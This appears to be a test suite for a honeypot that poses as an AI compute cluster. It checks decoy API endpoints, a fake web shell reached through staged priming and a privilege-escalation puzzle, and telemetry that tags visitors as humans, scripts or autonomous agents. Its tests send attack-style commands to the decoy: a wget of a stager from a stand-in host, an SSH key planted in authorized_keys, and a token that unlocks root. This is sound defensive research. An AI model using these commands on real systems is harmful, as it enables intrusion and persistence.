#!/usr/bin/env python3
"""
Honeypot v4.5 Automated Deception, OpSec, Giveaway & Telemetry Test Suite.

Validates:
1. Sensitive data & OpSec hygiene across source files.
2. Reference & DeceptionBench giveaways (no kitchen-sink stacks, clean HTML/robots,
   uniform header posture, paid User-Cabinet LLM/MCP gating, universal Port 80 HTTP 426 redirect).
3. Blocked easy paths (403 dotfiles/backups, unprimed ?cmd= blocked) and creative
   multi-step PHP trigger chains + blind Shibboleth privilege-elevation gate.
4. Full adversary telemetry collection (Schema v5, JA4H, >64KB multipart & JSON quarantine
   without truncation, quarantine quota enforcement, sharded session tracking, single-write
   telemetry to events-YYYY-MM-DD.jsonl, 3-tier actor classification, Parquet compaction).
"""
import argparse
import datetime as dt
import glob
import hashlib
import http.cookiejar
import json
import os
import re
import ssl
import subprocess
import sys
import time
import unittest
import urllib.error
import urllib.parse
import urllib.request


TESTS_DIR = os.path.dirname(os.path.abspath(__file__))
REPO_ROOT = os.path.dirname(os.path.dirname(TESTS_DIR))
for _p in (
    os.path.join(REPO_ROOT, "env-stack"),
    os.path.join(REPO_ROOT, "logging", "sensor"),
    os.path.join(REPO_ROOT, "logging", "pipeline"),
):
    if os.path.isdir(_p) and _p not in sys.path:
        sys.path.insert(0, _p)
from stack_loader import load_stack_config, load_denylist_entries
STACK_CFG = load_stack_config()

CFG = {
    "source_dir": "/opt/honeypot",
    "base_url": "https://127.0.0.1",
    "http_url": "http://127.0.0.1",
    "static_only": False,
    "container": "php_honeypot",
    "log_dir": "",
    "parquet_dir": "",
    "skip_sniffer_check": False,
}


def make_opener(cookie_jar=None):
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    handlers = [urllib.request.HTTPSHandler(context=ctx)]
    if cookie_jar is not None:
        handlers.append(urllib.request.HTTPCookieProcessor(cookie_jar))
    return urllib.request.build_opener(*handlers)


def http_req(url, method="GET", data=None, headers=None, opener=None, timeout=15):
    if opener is None:
        opener = make_opener()
    hdrs = {"User-Agent": "AgoraDeceptionAudit/4.3"}
    if headers:
        hdrs.update(headers)
    if isinstance(data, str):
        body_bytes = data.encode("utf-8")
    else:
        body_bytes = data
    req = urllib.request.Request(url, data=body_bytes, headers=hdrs, method=method)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.getcode(), dict(resp.headers.items()), resp.read()
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers.items()), e.read()


def has_header_ci(headers, name):
    target = name.lower()
    return any(k.lower() == target for k in headers.keys())


def build_stage1_oom_multipart(boundary="----B7kQpoc618TestBoundary"):
    """Build >32KB multipart payload carrying PHP_SESSION_UPLOAD_PROGRESS for Stage-1 priming."""
    pad = "A" * 34000
    parts = [
        f"--{boundary}\r\nContent-Disposition: form-data; name=\"PHP_SESSION_UPLOAD_PROGRESS\"\r\n\r\nupload_progress_verify\r\n",
        f"--{boundary}\r\nContent-Disposition: form-data; name=\"pad\"\r\n\r\n{pad}\r\n",
        f"--{boundary}--\r\n",
    ]
    body = "".join(parts).encode("utf-8")
    ct = f"multipart/form-data; boundary={boundary}"
    return body, ct


class Test01_SensitiveInfoAndOpSec(unittest.TestCase):
    LEGACY_FORBIDDEN_STRINGS = [
        "dave_hobby_admin",
        "bayesian_dave",
        "agora-gpu-head-01",
        "agora-frontier",
        "agora_sequences_prod",
        "agora-mlflow-artifacts-prod",
        "Updateless_Decision_2019!",
        "sapadm",
        "c9a23d60-7685-4338-bdab-addf9e77eaea",
    ]

    def test_no_forbidden_strings_in_source(self):
        src_root = CFG["source_dir"]
        deny_ips = [d for d in load_denylist_entries() if re.match(r"^(?:[0-9]{1,3}\.){3}[0-9]{1,3}$", d)]
        forbidden = list(dict.fromkeys(self.LEGACY_FORBIDDEN_STRINGS + deny_ips))

        files = []
        for sub in (
            ("frontend", "public_entry"),
            ("frontend", "example"),
            ("frontend", "private"),
            ("fake-shell",),
            ("logging", "php"),
        ):
            files.extend(sorted(glob.glob(os.path.join(src_root, *sub, "*.php"))))
        for sub in (
            ("env-stack",),
            ("logging", "sensor"),
            ("logging", "pipeline"),
            ("sandbox",),
        ):
            for pat in ("*.php", "*.py", "*.sh", "*.yml", "Dockerfile"):
                files.extend(sorted(glob.glob(os.path.join(src_root, *sub, pat))))
        self.assertGreater(len(files), 0, f"No source files found under {src_root}")

        hits = []
        for fp in files:
            with open(fp, "r", encoding="utf-8", errors="replace") as f:
                text = f.read()
            for needle in forbidden:
                if needle in text:
                    hits.append(f"{os.path.basename(fp)}: {needle}")
        self.assertEqual(hits, [], f"Forbidden sensitive/legacy strings found: {hits}")

    def test_no_backup_or_vcs_files_in_webroot(self):
        src_dir = os.path.join(CFG["source_dir"], "frontend", "public_entry")
        bad_files = []
        for entry in os.listdir(src_dir):
            low = entry.lower()
            if low.endswith((".bak", ".old", ".orig", ".swp")) or ".bak-" in low or low in (".env", ".git"):
                bad_files.append(entry)
        self.assertEqual(bad_files, [], f"Sensitive/backup artifacts in webroot src/: {bad_files}")


class LiveOnlyTestCase(unittest.TestCase):
    def setUp(self):
        if CFG["static_only"]:
            self.skipTest("Skipping live HTTP/telemetry tests in --static-only mode")


class Test02_ReferenceAndDeceptionBenchGiveaways(LiveOnlyTestCase):
    def test_no_kitchen_sink_stacks(self):
        base = CFG["base_url"]
        dead_paths = [
            "/ws_utc/config.do",
            "/wls-wsat/CoordinatorPortType",
            "/CFIDE/administrator/index.cfm",
            "/sap/bc/gui",
            "/geoserver/ows",
            "/actuator/env",
            "/manager/html",
            "/nodes",
            "/api/2.0/mlflow/experiments/list",
            "/lab",
        ]
        forbidden_markers = [
            "WFS_Capabilities",
            "TornadoServer",
            "uvicorn",
            'Basic realm="Tomcat',
            "Web Service Test Client",
            "ColdFusion Administrator",
            "SAPChartCustomizing",
        ]
        for path in dead_paths:
            code, hdrs, body = http_req(f"{base}{path}")
            body_text = body.decode("utf-8", errors="replace")
            self.assertEqual(code, 404, f"Expected 404 for removed stack route {path}, got {code}")
            self.assertFalse(has_header_ci(hdrs, "X-Powered-By"), f"X-Powered-By leaked on {path}")
            srv = hdrs.get("Server", hdrs.get("server", ""))
            self.assertNotIn("TornadoServer", srv)
            self.assertNotIn("uvicorn", srv)
            for marker in forbidden_markers:
                self.assertNotIn(marker, body_text, f"Legacy stack marker '{marker}' leaked on {path}")

        # Next-Action header must not trigger Next.js RSC emulation
        code, hdrs, body = http_req(f"{base}/", headers={"Next-Action": "a1b2c3d4"})
        body_text = body.decode("utf-8", errors="replace")
        self.assertEqual(code, 200)
        self.assertFalse(has_header_ci(hdrs, "X-Powered-By"))
        self.assertNotIn("NEXT_REDIRECT", body_text)
        self.assertNotIn("text/x-component", hdrs.get("Content-Type", ""))

    def test_clean_html_and_robots_txt(self):
        base = CFG["base_url"]
        code, _, body = http_req(f"{base}/")
        self.assertEqual(code, 200)
        html = body.decode("utf-8", errors="replace")
        for marker in ("ThinkPHP", "GeoServer", "CKFinder", "/actuator/env", "Internal Connectors:"):
            self.assertNotIn(marker, html, f"HTML giveaway '{marker}' found on /")

        code_r, _, body_r = http_req(f"{base}/robots.txt")
        self.assertEqual(code_r, 200)
        robots = body_r.decode("utf-8", errors="replace")
        for marker in (".env", "wallet_info", "actuator", "geoserver", "ckfinder", "code/blocks/exec"):
            self.assertNotIn(marker, robots, f"robots.txt giveaway '{marker}' found")

    def test_uniform_header_hygiene(self):
        base = CFG["base_url"]
        for path in ("/", "/login.php", "/usercabinet", "/nonexistent-404-check", "/v1/chat/completions"):
            _, hdrs, _ = http_req(f"{base}{path}")
            self.assertFalse(has_header_ci(hdrs, "X-Powered-By"), f"X-Powered-By present on {path}")

    def test_paid_usercabinet_llm_and_mcp_gating(self):
        base = CFG["base_url"]
        gated = [
            ("GET", "/v1/models", None),
            ("POST", "/v1/chat/completions", '{"model":"test","messages":[{"role":"user","content":"hi"}]}'),
            ("GET", "/api/tags", None),
            ("POST", "/api/pull", '{"name":"qwen3:8b"}'),
            ("POST", "/api/mcp", '{"jsonrpc":"2.0","id":1,"method":"tools/list"}'),
        ]
        for method, path, payload in gated:
            hdrs_in = {"Content-Type": "application/json"} if payload else {}
            code, _, body = http_req(f"{base}{path}", method=method, data=payload, headers=hdrs_in)
            text = body.decode("utf-8", errors="replace")
            self.assertEqual(code, 401, f"Expected 401 on unauthenticated {method} {path}, got {code}")
            self.assertIn("usage: api key found in your user cabinet", text.lower())
            self.assertIn("/usercabinet", text)

        static_key = STACK_CFG.get("canary", {}).get("static_api_key", "sk-cluster-revoked-2026-00000000000000")
        short_pref = STACK_CFG.get("canary", {}).get("short_key_prefix", "sk-cluster-")
        domain = STACK_CFG.get("domain", "compute-archive.example.org")

        # Revoked decoy key from VFS -> HTTP 402 billing error
        code_402, _, body_402 = http_req(
            f"{base}/v1/chat/completions",
            method="POST",
            data='{"model":"llama3.3","messages":[{"role":"user","content":"ping"}]}',
            headers={
                "Content-Type": "application/json",
                "Authorization": f"Bearer {static_key}",
            },
        )
        text_402 = body_402.decode("utf-8", errors="replace")
        self.assertEqual(code_402, 402, f"Expected 402 for revoked canary key, got {code_402}: {text_402}")
        self.assertIn("/usercabinet", text_402)

        # User Cabinet page accessible
        code_cab, _, body_cab = http_req(f"{base}/usercabinet")
        text_cab = body_cab.decode("utf-8", errors="replace")
        self.assertEqual(code_cab, 200)
        if os.path.isdir(os.path.join(CFG["source_dir"], "frontend", "private")):
            self.assertIn("User Cabinet", text_cab)
            self.assertIn(short_pref, text_cab)
            self.assertIn("<form", text_cab.lower())

    def test_universal_port80_redirect_and_robots_exception(self):
        http_base = CFG["http_url"]
        domain = STACK_CFG.get("domain", "compute-archive.example.org")
        for path in ("/", "/.env", "/v1/models", "/?cmd=id"):
            code_80, hdrs_80, body_80 = http_req(f"{http_base}{path}")
            text_80 = body_80.decode("utf-8", errors="replace")
            self.assertEqual(code_80, 426, f"Expected HTTP 426 Upgrade Required on Port 80 {path}, got {code_80}")
            self.assertIn(f"https://{domain}", text_80)
            self.assertFalse(has_header_ci(hdrs_80, "Strict-Transport-Security"), f"HSTS leaked on plain HTTP {path}")

        code_rob, _, body_rob = http_req(f"{http_base}/robots.txt")
        self.assertEqual(code_rob, 200, f"Expected 200 on Port 80 /robots.txt, got {code_rob}")
        self.assertIn(f"Sitemap: https://{domain}/sitemap.xml", body_rob.decode("utf-8", errors="replace"))

        code_sm, _, body_sm = http_req(f"{http_base}/sitemap.xml")
        self.assertEqual(code_sm, 200, f"Expected 200 on Port 80 /sitemap.xml, got {code_sm}")
        self.assertIn("<urlset", body_sm.decode("utf-8", errors="replace"))


class Test03_EasyPathsBlockedAndCreativeChains(LiveOnlyTestCase):
    def test_01_easy_dotfiles_backups_and_unprimed_cmd_blocked(self):
        base = CFG["base_url"]
        for path in ("/.env", "/.git/config", "/wallet_info/", "/backups/agora.sql"):
            code, _, body = http_req(f"{base}{path}")
            self.assertEqual(code, 403, f"Expected 403 Forbidden on {path}, got {code}")
            self.assertFalse(body.startswith(b"\x89PNG"), f"Corrupt PNG tarpit leaked on {path}")

        # Fresh empty cookie jar: naive unprimed ?cmd= must NOT enter shell
        fresh_opener = make_opener(http.cookiejar.CookieJar())
        code1, _, b1 = http_req(f"{base}/?cmd=uname+-a", opener=fresh_opener)
        t1 = b1.decode("utf-8", errors="replace")
        self.assertEqual(code1, 200)
        hostname = STACK_CFG.get("hostname", "atlas-compute-01")
        self.assertNotIn(f"Linux {hostname}", t1)

        code2, _, b2 = http_req(
            f"{base}/",
            method="POST",
            data="cmd=id",
            headers={"Content-Type": "application/x-www-form-urlencoded"},
            opener=fresh_opener,
        )
        t2 = b2.decode("utf-8", errors="replace")
        self.assertNotIn("uid=33(www-data)", t2)

    def test_02_creative_multistep_chain_and_antidetection_captcha(self):
        base = CFG["base_url"]
        cj = http.cookiejar.CookieJar()
        opener = make_opener(cj)

        # Stage-1: CVE-2026-109618 OOM priming with stateful PHPSESSID cookie
        s1_body, s1_ct = build_stage1_oom_multipart()
        code_s1, _, body_s1 = http_req(
            f"{base}/",
            method="POST",
            data=s1_body,
            headers={"Content-Type": s1_ct},
            opener=opener,
        )
        self.assertEqual(code_s1, 500, f"Expected 500 OOM priming, got {code_s1}")
        self.assertIn("Allowed memory size", body_s1.decode("utf-8", errors="replace"))
        self.assertTrue(any(c.name == "PHPSESSID" for c in cj), "Stage-1 did not set PHPSESSID cookie")

        def run_shell(cmd_str):
            q = urllib.parse.quote_plus(cmd_str)
            c, hdrs, b = http_req(f"{base}/?cmd={q}", opener=opener)
            self.assertEqual(c, 200)
            self.assertFalse(has_header_ci(hdrs, "X-Powered-By"))
            return b.decode("utf-8", errors="replace")

        # POSIX uname flags & hostname
        self.assertEqual(run_shell("uname -s").strip(), "Linux")
        self.assertEqual(run_shell("uname -m").strip(), "x86_64")
        self.assertEqual(run_shell("uname -r").strip(), "6.8.0-48-generic")
        hostname = STACK_CFG.get("hostname", "atlas-compute-01")
        self.assertEqual(run_shell("uname -n").strip(), hostname)

        # Consistent HVT CPU specs
        self.assertEqual(run_shell("nproc").strip(), "64")
        cpuinfo = run_shell("cat /proc/cpuinfo")
        self.assertEqual(len(re.findall(r"^processor\s*:", cpuinfo, re.M)), 64)
        self.assertIn("avx2", cpuinfo)
        self.assertIn("avx512f", cpuinfo)

        # Live UTC wall-clock consistency (no hardcoded Nov 23)
        now_utc = dt.datetime.now(dt.timezone.utc)
        year_str = str(now_utc.year)
        month_day_re = rf"{now_utc.strftime('%b')}\s+{now_utc.day}\b"
        nv_out = run_shell("nvidia-smi")
        dt_out = run_shell("date -u")
        self.assertIn(year_str, nv_out)
        self.assertRegex(nv_out, month_day_re)
        self.assertIn(year_str, dt_out)
        self.assertRegex(dt_out, month_day_re)

        # Egress-oracle mitigation (must match eth0 real public IP, never RFC 5737 TEST-NET-2)
        egress_ip = run_shell("curl ifconfig.me").strip()
        self.assertRegex(egress_ip, r"^\d{1,3}(?:\.\d{1,3}){3}$")
        self.assertFalse(egress_ip.startswith(("198.51.100.", "192.0.2.", "203.0.113.")))
        self.assertIn(f"inet {egress_ip}", run_shell("ip a"))

        shib = STACK_CFG.get("shibboleth", {})
        shib_bin = shib.get("bin_path", "/usr/local/bin/cluster-elevate")
        shib_seed = shib.get("seed_path", "/var/run/cluster/epoch_seed.txt")
        shib_vault = shib.get("vault_keys_path", "/root/cluster_vault/keys.txt")
        shib_suffix = shib.get("token_suffix", "atlas")
        env_master = STACK_CFG.get("canary", {}).get("env_master_var", "CLUSTER_MASTER_TOKEN")

        # Anti-script privilege-escalation CAPTCHA (Blind Shibboleth Gate)
        self.assertEqual(run_shell("whoami").strip(), "www-data")
        self.assertIn("Permission denied", run_shell(f"cat {shib_vault}"))

        sudo_out = run_shell("sudo -l")
        self.assertIn(shib_bin, sudo_out)

        seed = run_shell(f"cat {shib_seed}").strip()
        self.assertRegex(seed, r"^[0-9a-f]{6}$")

        # Wrong token fails to elevate
        wrong_out = run_shell(f"{shib_bin} --token=000000-{shib_suffix}")
        self.assertIn("Maintenance guard active", wrong_out)
        self.assertEqual(run_shell("whoami").strip(), "www-data")

        # Solved reversed-seed token unlocks root & vault
        expected_tok = f"{seed[::-1]}-{shib_suffix}"
        ok_out = run_shell(f"{shib_bin} --token={expected_tok}")
        self.assertIn("uid=0(root)", ok_out)
        self.assertEqual(run_shell("whoami").strip(), "root")
        vault = run_shell(f"cat {shib_vault}")
        self.assertIn(env_master, vault)


class Test04_AdversaryTelemetryAndCompaction(LiveOnlyTestCase):
    def test_telemetry_capture_quarantine_and_compaction(self):
        base = CFG["base_url"]
        src_root = CFG["source_dir"]
        log_dir = CFG["log_dir"] or os.path.join(src_root, "logs")
        today = dt.datetime.now(dt.timezone.utc).strftime("%Y-%m-%d")
        events_path = os.path.join(log_dir, f"events-{today}.jsonl")
        legacy_path = os.path.join(log_dir, "honeypot.jsonl")
        quar_dir = os.path.join(log_dir, "quarantine")

        legacy_size_before = os.path.getsize(legacy_path) if os.path.exists(legacy_path) else 0
        events_lines_before = 0
        if os.path.exists(events_path):
            with open(events_path, "r", encoding="utf-8", errors="replace") as f_bef:
                events_lines_before = sum(1 for ln in f_bef if ln.strip())

        # (a) Blocked naive probe with dropper URL must still log shell_probe, cmd_text, malware_urls
        naive_opener = make_opener(http.cookiejar.CookieJar())
        test_stager_url = "http://198.51.100.77/v43_unit_stager.sh"
        http_req(f"{base}/?cmd=wget+{urllib.parse.quote_plus(test_stager_url)}", opener=naive_opener)

        # (b) 100 KB Agent JSON body to 401-gated /v1/chat/completions must quarantine full 100 KB body without 64 KB truncation
        target_json_len = 102400
        prefix_obj = {
            "model": STACK_CFG.get("services", {}).get("primary_api_model", "cluster/Llama-3.3-70B-Instruct"),
            "messages": [{"role": "user", "content": "__PAD__"}],
        }
        base_str = json.dumps(prefix_obj)
        pad_needed = target_json_len - (len(base_str) - len("__PAD__"))
        big_json_bytes = base_str.replace("__PAD__", "J" * pad_needed).encode("utf-8")
        self.assertEqual(len(big_json_bytes), target_json_len)
        big_sha = hashlib.sha256(big_json_bytes).hexdigest()
        code_big, _, _ = http_req(
            f"{base}/v1/chat/completions",
            method="POST",
            data=big_json_bytes,
            headers={"Content-Type": "application/json"},
        )
        self.assertEqual(code_big, 401)
        quar_file = os.path.join(quar_dir, f"{big_sha}.agent_json.sample")
        self.assertTrue(os.path.exists(quar_file), f"Missing quarantined 100 KB agent JSON: {quar_file}")
        with open(quar_file, "rb") as qf:
            saved_json_bytes = qf.read()
        self.assertEqual(len(saved_json_bytes), target_json_len, "100 KB Agent JSON was truncated in quarantine!")
        self.assertEqual(hashlib.sha256(saved_json_bytes).hexdigest(), big_sha)

        # (b2) 150 KB Multipart upload must write exact 153600-byte .sample file without 64 KB truncation
        mp_payload = (b"\x7fELF_AGORA_150KB_VERIFY_" + os.urandom(32)) * 3000
        mp_payload = mp_payload[:153600]
        self.assertEqual(len(mp_payload), 153600)
        mp_sha = hashlib.sha256(mp_payload).hexdigest()
        mp_boundary = "----AgoraV45MultipartVerifyBoundary"
        mp_body = (
            f"--{mp_boundary}\r\n"
            f'Content-Disposition: form-data; name="upload_file"; filename="verify_150kb.bin"\r\n'
            f"Content-Type: application/octet-stream\r\n\r\n"
        ).encode("utf-8") + mp_payload + f"\r\n--{mp_boundary}--\r\n".encode("utf-8")
        code_mp, _, _ = http_req(
            f"{base}/",
            method="POST",
            data=mp_body,
            headers={"Content-Type": f"multipart/form-data; boundary={mp_boundary}"},
        )
        # >32 KB multipart legitimately hits the Stage-1 OOM simulation (500); smaller unprimed uploads get 403
        self.assertIn(code_mp, (403, 500))
        mp_sample_path = os.path.join(quar_dir, f"{mp_sha}.sample")
        self.assertTrue(os.path.exists(mp_sample_path), f"Missing 150 KB multipart sample: {mp_sample_path}")
        with open(mp_sample_path, "rb") as mf:
            saved_mp = mf.read()
        self.assertEqual(len(saved_mp), 153600, f"Expected 153600 bytes for 150 KB upload, got {len(saved_mp)}")
        self.assertEqual(hashlib.sha256(saved_mp).hexdigest(), mp_sha)

        # (c) POST /usercabinet credential attempt
        http_req(
            f"{base}/usercabinet",
            method="POST",
            data="username=test_operator_v43&password=CabinetTestPass!99",
            headers={"Content-Type": "application/x-www-form-urlencoded"},
        )

        # (d) Revoked canary key on /v1/chat/completions
        http_req(
            f"{base}/v1/chat/completions",
            method="POST",
            data='{"model":"llama3.3","messages":[{"role":"user","content":"probe"}]}',
            headers={
                "Content-Type": "application/json",
                "Authorization": f"Bearer {STACK_CFG.get('canary', {}).get('static_api_key', 'sk-cluster-revoked-2026-00000000000000')}",
            },
        )

        # (e) Primed shell session with rival eviction, SSH key plant, crontab, and CAPTCHA solve
        cj = http.cookiejar.CookieJar()
        s_opener = make_opener(cj)
        s1_body, s1_ct = build_stage1_oom_multipart()
        http_req(f"{base}/", method="POST", data=s1_body, headers={"Content-Type": s1_ct}, opener=s_opener)
        time.sleep(0.5)
        http_req(f"{base}/?cmd={urllib.parse.quote_plus('pkill xmrig')}", opener=s_opener)
        ssh_cmd = 'echo "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAITestUnitKey" >> ~/.ssh/authorized_keys'
        http_req(f"{base}/?cmd={urllib.parse.quote_plus(ssh_cmd)}", opener=s_opener)
        http_req(f"{base}/?cmd={urllib.parse.quote_plus('crontab -l')}", opener=s_opener)
        shib = STACK_CFG.get("shibboleth", {})
        shib_bin = shib.get("bin_path", "/usr/local/bin/cluster-elevate")
        shib_seed = shib.get("seed_path", "/var/run/cluster/epoch_seed.txt")
        shib_suffix = shib.get("token_suffix", "atlas")
        _, _, seed_b = http_req(f"{base}/?cmd={urllib.parse.quote_plus(f'cat {shib_seed}')}", opener=s_opener)
        seed = seed_b.decode("utf-8", errors="replace").strip()
        solve_cmd = f"{shib_bin} --token={seed[::-1]}-{shib_suffix}"
        http_req(f"{base}/?cmd={urllib.parse.quote_plus(solve_cmd)}", opener=s_opener)

        # Read tail of events-YYYY-MM-DD.jsonl
        self.assertTrue(os.path.exists(events_path), f"Missing telemetry file {events_path}")
        with open(events_path, "r", encoding="utf-8", errors="replace") as f:
            lines = [ln.strip() for ln in f if ln.strip()]
        recent = [json.loads(ln) for ln in lines[-40:]]

        # Validate Schema v5 structure & JA4H
        ja4h_re = re.compile(r"^[a-z]{2}\d{2}[cn][rn]\d{2}[a-z0-9]{4}_[0-9a-f]{12}_[0-9a-f]{12}$")
        for r in recent[-10:]:
            self.assertEqual(r.get("schema_ver"), 5)
            self.assertTrue(r.get("valid"), f"Invalid row logged: {r.get('invalid_fields')}")
            self.assertEqual(r.get("invalid_fields"), "")
            self.assertEqual(len(r), 83)
            self.assertRegex(r.get("ja4h", ""), ja4h_re)

        self.assertTrue(any(r.get("inter_req_ms", -1) >= 0 for r in recent[-10:]))

        # Check (a) naive blocked probe logged telemetry
        naive_rows = [r for r in recent if test_stager_url in r.get("malware_urls", "")]
        self.assertTrue(naive_rows, "Naive blocked probe did not log malware_urls")
        self.assertTrue(naive_rows[-1].get("shell_probe"))
        self.assertIn("wget", naive_rows[-1].get("cmd_text", ""))

        # Check (c) user_cabinet POST logged credentials
        cab_rows = [r for r in recent if r.get("route_class") == "user_cabinet" and r.get("cred_user") == "test_operator_v43"]
        self.assertTrue(cab_rows, "POST /usercabinet did not log user_cabinet + cred_user")
        self.assertTrue(cab_rows[-1].get("cred_pw_sha12"))

        # Check (d) revoked bearer token logged canary_hit + shibboleth_stage=attempted
        rev_rows = [r for r in recent if r.get("status") == 402 and r.get("route_class") == "ai_cluster_lure"]
        self.assertTrue(rev_rows, "Revoked bearer token did not log 402 ai_cluster_lure")
        self.assertTrue(rev_rows[-1].get("canary_hit"))
        self.assertEqual(rev_rows[-1].get("shibboleth_stage"), "attempted")

        # Check (e) post-entry shell behaviors, SSH key, and autonomous_agent classification
        behaviors_seen = set()
        for r in recent:
            for b in str(r.get("shell_behaviors", "")).split(","):
                if b:
                    behaviors_seen.add(b)
        for expected_b in ("rival_eviction", "ssh_key_plant", "cron_persist", "privesc_captcha_solved"):
            self.assertIn(expected_b, behaviors_seen, f"Missing shell behavior tag {expected_b}")

        self.assertTrue(
            any("AAAAC3NzaC1lZDI1NTE5AAAAITestUnitKey" in r.get("captured_ssh_keys", "") for r in recent),
            "Captured SSH key missing from telemetry",
        )
        self.assertTrue(
            any(r.get("actor_class") == "autonomous_agent" and r.get("shibboleth_stage") == "solved" for r in recent),
            "Expected autonomous_agent classification on solved shibboleth session",
        )

        # Verify 3-tier classifyActor() directly in PHP (human_operator vs autonomous_agent vs dfa_script)
        php_check = (
            "require '/opt/honeypot_app/logging/php/logger.php';"
            "$h1 = Agora_Logger::classifyActor(['shibboleth_stage'=>'solved','inter_req_ms'=>11500,'step_num'=>4], ['session_shibboleth_stage'=>'solved','median_dwell_ms'=>11500], []);"
            "$h2 = Agora_Logger::classifyActor(['shibboleth_stage'=>'none','inter_req_ms'=>500,'step_num'=>2], [], ['mark_human'=>true]);"
            "$a1 = Agora_Logger::classifyActor(['shibboleth_stage'=>'solved','inter_req_ms'=>1500,'step_num'=>4], ['session_shibboleth_stage'=>'solved','median_dwell_ms'=>1500], []);"
            "$d1 = Agora_Logger::classifyActor(['shibboleth_stage'=>'none','inter_req_ms'=>120,'step_num'=>3], ['median_dwell_ms'=>120], []);"
            "echo json_encode([$h1,$h2,$a1,$d1]);"
        )
        proc_php = subprocess.run(
            ["docker", "exec", CFG["container"], "php", "-r", php_check],
            capture_output=True,
            text=True,
            check=True,
        )
        tiers = json.loads(proc_php.stdout.strip())
        self.assertEqual(tiers, ["human_operator", "human_operator", "autonomous_agent", "dfa_script"])

        # Verify Quarantine Quota Guard (Issue #2) enforces daily max files cleanly
        php_quota_check = (
            "require '/opt/honeypot_app/logging/php/quarantine_guard.php';"
            "$td = '/tmp/agora_qtest_' . bin2hex(random_bytes(4));"
            "@mkdir($td, 0777, true);"
            "@unlink('/tmp/agora_quarantine_quota.json');"
            "putenv('AGORA_QUARANTINE_DAILY_MAX_FILES=3');"
            "$res = [];"
            "for ($i = 1; $i <= 4; $i++) {"
            "  $b = 'sample_payload_' . $i . '_' . bin2hex(random_bytes(8));"
            "  $s = hash('sha256', $b);"
            "  $res[] = Agora_Quarantine_Guard::writeSample($td, $s, 'sample', $b, ['ip' => '198.51.100.' . $i]);"
            "}"
            "putenv('AGORA_QUARANTINE_DAILY_MAX_FILES');"
            "@unlink('/tmp/agora_quarantine_quota.json');"
            "foreach (glob($td . '/*') as $f) { @unlink($f); }"
            "@rmdir($td);"
            "echo json_encode($res);"
        )
        proc_quota = subprocess.run(
            ["docker", "exec", CFG["container"], "php", "-r", php_quota_check],
            capture_output=True,
            text=True,
            check=True,
        )
        quota_res = json.loads(proc_quota.stdout.strip())
        self.assertEqual(quota_res, [True, True, True, False], f"Expected 3 writes then quota rejection, got {quota_res}")

        # Verify Sharded Session Cap (Issue #3) inside target container /tmp/agora_sess/
        proc_shards = subprocess.run(
            ["docker", "exec", CFG["container"], "php", "-r", "echo count(glob('/tmp/agora_sess/shard_*.json'));"],
            capture_output=True,
            text=True,
            check=True,
        )
        self.assertGreater(int(proc_shards.stdout.strip()), 0, "Expected sharded session files under /tmp/agora_sess/")

        # Verify Single-Write Telemetry (Issue #4): events-YYYY-MM-DD.jsonl grew while legacy honeypot.jsonl had 0 new bytes
        legacy_size_after = os.path.getsize(legacy_path) if os.path.exists(legacy_path) else 0
        self.assertEqual(
            legacy_size_after,
            legacy_size_before,
            f"Legacy honeypot.jsonl grew from {legacy_size_before} to {legacy_size_after} bytes (dual-write regression!)",
        )
        self.assertGreater(len(lines), events_lines_before, "events-YYYY-MM-DD.jsonl did not receive new lines")

        # Verify Parquet compaction passes with 0 rejected
        compact_py = os.path.join(src_root, "logging", "pipeline", "compact.py")
        compact_cmd = ["python3", compact_py, today]
        if CFG["log_dir"] or CFG["parquet_dir"]:
            parquet_dir = CFG["parquet_dir"] or os.path.join(src_root, "parquet")
            compact_cmd = [sys.executable, compact_py, today, log_dir, parquet_dir]
        proc_cmp = subprocess.run(
            compact_cmd,
            capture_output=True,
            text=True,
            check=True,
        )
        self.assertIn("0 rejected", proc_cmp.stdout, f"Compaction had rejections: {proc_cmp.stdout}")


def main():
    parser = argparse.ArgumentParser(description="Honeypot v4.3 Deception & Telemetry Test Suite")
    parser.add_argument("--source-dir", default="/opt/honeypot")
    parser.add_argument("--base-url", default="https://127.0.0.1")
    parser.add_argument("--http-url", default="http://127.0.0.1")
    parser.add_argument("--static-only", action="store_true")
    parser.add_argument("--container", default="php_honeypot", help="Docker container name for PHP checks")
    parser.add_argument("--log-dir", default="", help="Override telemetry log directory for isolated staging runs")
    parser.add_argument("--parquet-dir", default="", help="Override Parquet output directory for isolated staging runs")
    parser.add_argument("--skip-sniffer-check", action="store_true", help="Accepted for staging parity with attribution suite")
    args, remaining = parser.parse_known_args()

    CFG["source_dir"] = args.source_dir
    CFG["base_url"] = args.base_url.rstrip("/")
    CFG["http_url"] = args.http_url.rstrip("/")
    CFG["static_only"] = args.static_only
    CFG["container"] = args.container
    CFG["log_dir"] = args.log_dir
    CFG["parquet_dir"] = args.parquet_dir
    CFG["skip_sniffer_check"] = args.skip_sniffer_check

    suite = unittest.defaultTestLoader.loadTestsFromModule(sys.modules[__name__])
    runner = unittest.TextTestRunner(verbosity=2)
    result = runner.run(suite)
    sys.exit(0 if result.wasSuccessful() else 1)


if __name__ == "__main__":
    main()
